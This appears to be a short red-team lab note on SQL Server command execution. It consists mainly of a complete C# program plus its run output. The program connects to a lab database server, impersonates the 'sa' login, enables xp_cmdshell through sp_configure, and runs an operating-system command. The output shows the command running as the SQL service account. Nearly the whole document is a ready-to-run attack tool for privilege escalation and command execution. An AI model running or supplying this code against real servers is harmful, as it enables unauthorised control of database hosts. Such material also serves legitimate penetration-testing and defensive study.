# xp\_cmdshell

This is well known method, we might find that _xp\_cmdshell_ is blocked or monitored

```csharp
using System;
using System.Collections.Generic;
using System.Linq;
using System.Text;
using System.Threading.Tasks;
using System.Data.SqlClient;

namespace SQLCE
{
    internal class Program
    {   
        static void Main(string[] args)
        {   
            string sqlServer = "mssqlsrv.xdrlab.local";
            string database = "master";
            string conString = "Server = " + sqlServer + "; Database = " + database + "; Integrated Security = True;";
            SqlConnection con = new SqlConnection(conString);

            try 
            {   
                con.Open();
                Console.WriteLine("Auth success!");
            }   
            catch
            {   
                Console.WriteLine("Auth failed!");
                Environment.Exit(0);
            }   

            String impersonateUser = "EXECUTE AS LOGIN = 'sa';";
            
            // To activate the advanced options
            String enable_xpcmd = "EXEC sp_configure 'show advanced options', 1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;";

            String execCmd = "EXEC xp_cmdshell whoami";
            SqlCommand command = new SqlCommand(impersonateUser, con);
            SqlDataReader reader = command.ExecuteReader();
            reader.Close();

            command = new SqlCommand(enable_xpcmd, con);
            reader = command.ExecuteReader();
            reader.Close();

            command = new SqlCommand(execCmd, con);
            reader = command.ExecuteReader();
            reader.Read();
            Console.WriteLine("Result of command is: " + reader[0]);
            reader.Close();

            con.Close();
        }   
    }
}
```

Execution result is below

```powershell
PS C:\> SQLCE.exe
Auth Success!
Result of command is : nt service\mssqlserver
```
